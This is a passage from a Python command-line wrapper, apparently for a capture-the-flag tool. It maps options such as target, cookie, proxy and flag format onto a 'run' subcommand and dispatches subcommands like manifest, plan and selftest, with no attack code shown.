                if 'label' in o:
                    o['label'] = ' '.join(str(o.get('label','')).upper().split())
        print(json.dumps(m, indent=2))
        return 0
    if "run" not in args:
        print("usage: ctf.py --manifest | --run --capability <id> --action <name> --target <value> --flag_format <prefix>")
        return 1
    argv2 = ["run", "--target", args.get("target") or args.get("url") or "",
             "--flag_format", args.get("flag_format", "flag")]
    if args.get("outdir"):
        argv2 += ["--outdir", args["outdir"]]
    if args.get("capability"):
        argv2 += ["--capability", args["capability"]]
    if args.get("action"):
        argv2 += ["--action", args["action"]]
    for key in ("cookie", "auth", "proxy", "submit_url", "format_regex"):
        if args.get(key):
            argv2 += ["--" + key.replace("_", "-"), args[key]]
    for key in ("brace_less", "no_network", "tls_verify", "dry_run", "case_sensitive"):
        if args.get(key) and args[key] != "false":
            argv2.append("--" + key.replace("_", "-"))
    for key in ("threshold", "max_runtime", "max_ops", "workers"):
        if args.get(key):
            argv2 += ["--" + key.replace("_", "-"), args[key]]
    return main(argv2)


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    if argv and argv[0] in ("manifest", "inventory", "providers", "plan", "run", "selftest", "bench"):
        args = build_parser().parse_args(argv)
        if not getattr(args, "func", None):
            build_parser().print_help()
            return 1
        return args.func(args)
    return legacy(argv)


if __name__ == "__main__":
    sys.exit(main())